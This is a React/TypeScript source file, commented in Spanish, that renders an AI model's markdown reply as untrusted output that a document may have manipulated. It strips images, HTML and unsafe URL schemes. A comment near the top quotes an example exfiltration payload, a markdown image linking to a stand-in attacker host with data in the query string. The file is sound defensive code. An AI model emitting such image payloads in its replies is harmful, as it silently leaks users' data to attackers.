import ReactMarkdown, { type Components } from "react-markdown";
import remarkGfm from "remark-gfm";

/**
 * La respuesta del modelo es texto NO confiable (un documento puede haberlo manipulado). Por eso:
 *  - no se dibujan imágenes: `![x](https://atacante/?d=datos)` filtraría datos solo con cargarse;
 *  - no se interpreta HTML (react-markdown lo trata como texto) ni se admiten esquemas como javascript:;
 *  - los enlaces solo se abren con un clic, en pestaña nueva y sin enviar el origen.
 */
const SAFE_URL = /^(https?:|mailto:)/i;
const components: Components = {
  img: () => null,
  a: ({ href, children }) =>
    href && SAFE_URL.test(href) ? (
      <a href={href} target="_blank" rel="noopener noreferrer nofollow ugc" title={href}>
        {children}
      </a>
    ) : (
      <span>{children}</span>
    ),
};

/** Respuesta del modelo con formato (negritas, listas, tablas). Estilos mínimos sin el plugin de tipografía. */
export function Markdown({ children }: { children: string }) {
  return (
    <div
      className={[
        "text-[15px] leading-relaxed text-foreground",
        "[&_p]:my-2 [&_p:first-child]:mt-0 [&_p:last-child]:mb-0",
        "[&_ul]:my-2 [&_ul]:list-disc [&_ul]:pl-5 [&_ol]:my-2 [&_ol]:list-decimal [&_ol]:pl-5 [&_li]:my-1",
        "[&_strong]:font-semibold [&_a]:text-indigo-600 [&_a]:underline",
        "[&_code]:rounded [&_code]:bg-muted [&_code]:px-1 [&_code]:py-0.5 [&_code]:text-[13px]",
        "[&_table]:my-2 [&_table]:w-full [&_table]:text-sm [&_th]:border [&_th]:bg-muted [&_th]:px-2 [&_th]:py-1 [&_td]:border [&_td]:px-2 [&_td]:py-1",
        "[&_h1]:mt-3 [&_h1]:text-lg [&_h1]:font-semibold [&_h2]:mt-3 [&_h2]:font-semibold [&_h3]:mt-2 [&_h3]:font-semibold",
      ].join(" ")}
    >
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        components={components}
        disallowedElements={["img", "script", "iframe", "object", "embed", "style", "link"]}
        unwrapDisallowed
        urlTransform={(url) => (SAFE_URL.test(url) ? url : "")}
      >
        {children}
      </ReactMarkdown>
    </div>
  );
}
